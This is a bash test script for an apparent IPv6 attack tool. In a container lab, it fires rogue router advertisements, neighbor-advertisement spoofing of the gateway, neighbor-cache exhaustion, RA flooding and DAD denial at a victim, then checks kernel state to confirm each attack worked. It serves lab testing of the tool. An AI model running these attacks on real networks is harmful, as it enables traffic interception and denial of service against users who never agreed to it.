#!/usr/bin/env bash
# ptjanus6 Neighbor Discovery IMPACT tests.
#
# For each nd module: snapshot the target's real kernel state, fire the attack from the
# attacker node, re-snapshot, and assert the documented success signal actually happened.
# This proves effect on a live target - not just that the packet was well-formed.
#
# Usage (after `sudo clab deploy -t nd.clab.yml`):  sudo bash impact.sh
set -uo pipefail

LAB=ptjanus6-nd
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }

echo "== facts =="
ATT_MAC=$(on attacker cat /sys/class/net/eth1/address | tr -d '\r')
RTR_MAC=$(on router  cat /sys/class/net/eth1/address | tr -d '\r')
ATT_LL=$(onsh attacker "ip -6 addr show dev eth1 scope link | grep -oE 'fe80[0-9a-f:]+' | head -1")
echo "  attacker mac=$ATT_MAC ll=$ATT_LL ; router mac=$RTR_MAC"

echo "== baseline: (re)start radvd, let victim autoconfigure =="
on router pkill radvd 2>/dev/null || true
on router radvd -C /etc/radvd.conf || true
sleep 9
VIC_GLOBAL=$(onsh victim "ip -6 addr show dev eth1 | grep -oE '2001:db8:aaaa:[0-9a-f:]+' | head -1")
VIC_MAC=$(on victim cat /sys/class/net/eth1/address | tr -d '\r')
echo "  victim global=$VIC_GLOBAL mac=$VIC_MAC"
echo "  victim routes:"; on victim ip -6 route | sed 's/^/    /'

# ---------------------------------------------------------------- 1. rogue RA
echo "== nd-ra-rogue =="
on attacker $PT nd ra-rogue -i eth1 --attack --i-am-authorized \
   --target 2001:db8:dead:beef::/64 --prefix 2001:db8:dead:beef::/64 --count 3 --rate 2 >/dev/null 2>&1
sleep 4
if onsh victim "ip -6 addr show dev eth1 | grep -q 'dead:beef'"; then
  ok "victim autoconfigured an address in the rogue prefix 2001:db8:dead:beef::/64"
else no "victim did NOT autoconfigure the rogue prefix"; fi
if onsh victim "ip -6 route | grep -q \"default via ${ATT_LL}\""; then
  ok "victim installed a default route via the attacker"
else echo "  [info] no default route via attacker (RA router-lifetime/precedence dependent)"; fi

# ---------------------------------------------------------------- 2. NA spoof
echo "== nd-na-spoof (poison gateway 2001:db8:aaaa::1) =="
on victim ping6 -c1 -w2 2001:db8:aaaa::1 >/dev/null 2>&1 || true
on attacker $PT nd na-spoof -i eth1 --attack --i-am-authorized \
   --target 2001:db8:aaaa::/64 --impersonate 2001:db8:aaaa::1 --count 3 --rate 2 >/dev/null 2>&1
sleep 2
if onsh victim "ip -6 neigh | grep -i '2001:db8:aaaa::1 ' | grep -qi '$ATT_MAC'"; then
  ok "victim's neighbor cache now maps the gateway to the attacker's MAC ($ATT_MAC)"
else echo "  [info] gateway entry:"; onsh victim "ip -6 neigh | grep -i '2001:db8:aaaa::1' | sed 's/^/    /'"; no "gateway not poisoned to attacker MAC"; fi

# ---------------------------------------------------------------- 3. cache exhaustion
echo "== nd-cache-exhaust (flood router with unresolvable on-link dsts) =="
on router ip -6 neigh flush dev eth1 2>/dev/null || true
BASE=$(onsh router "ip -6 neigh | wc -l")
on attacker $PT nd cache-exhaust -i eth1 --attack --i-am-authorized \
   --target 2001:db8:aaaa::/64 --prefix 2001:db8:aaaa::/64 \
   --router 2001:db8:aaaa::1 --router-mac "$RTR_MAC" --num 400 >/dev/null 2>&1
sleep 2
AFTER=$(onsh router "ip -6 neigh | wc -l")
STUCK=$(onsh router "ip -6 neigh | grep -E 'INCOMPLETE|FAILED' | wc -l")
echo "  router neighbor entries: ${BASE} -> ${AFTER} (unresolved INCOMPLETE/FAILED: ${STUCK})"
# The decisive signal is a pile of never-completing entries; the kernel GC/NS-rate-limits
# the absolute total, so key on the unresolved count rather than raw table growth.
if [ "${STUCK:-0}" -gt 40 ]; then
  ok "router neighbor cache flooded with ${STUCK} unresolvable entries (table ${BASE}->${AFTER})"
else no "router neighbor cache did not fill with unresolved entries"; fi

# ---------------------------------------------------------------- 4. RA flood
echo "== nd-ra-flood (many random prefixes) =="
BASE=$(onsh victim "ip -6 addr show dev eth1 | grep -c inet6")
on attacker $PT nd ra-flood -i eth1 --attack --i-am-authorized \
   --target 2001:db8::/16 --num 40 >/dev/null 2>&1
sleep 5
AFTER=$(onsh victim "ip -6 addr show dev eth1 | grep -c inet6")
echo "  victim inet6 address count: ${BASE} -> ${AFTER}"
if [ "${AFTER:-0}" -gt $(( BASE + 3 )) ]; then
  ok "victim autoconfigured many extra addresses from the flood (${BASE}->${AFTER})"
else no "victim address count did not grow as expected"; fi

# ---------------------------------------------------------------- 5. DAD denial
echo "== nd-dad-dos (reactive: answer every DAD probe) =="
onbg attacker $PT nd dad-dos -i eth1 --attack --i-am-authorized \
   --target 2001:db8:aaaa::/64 --timeout 25
sleep 2
on victim ip -6 addr add 2001:db8:aaaa::777/64 dev eth1 2>/dev/null || true
sleep 4
if onsh victim "ip -6 addr show dev eth1 | grep '777' | grep -qi dadfailed"; then
  ok "victim's new address 2001:db8:aaaa::777 went dadfailed (DAD denied)"
else echo "  [info]"; onsh victim "ip -6 addr show dev eth1 | grep 777 | sed 's/^/    /'"; no "victim address did not go dadfailed"; fi
on victim ip -6 addr del 2001:db8:aaaa::777/64 dev eth1 2>/dev/null || true

echo ""
echo "==================== IMPACT RESULTS: ${PASS} passed, ${FAIL} failed ===================="
exit $(( FAIL > 0 ? 1 : 0 ))
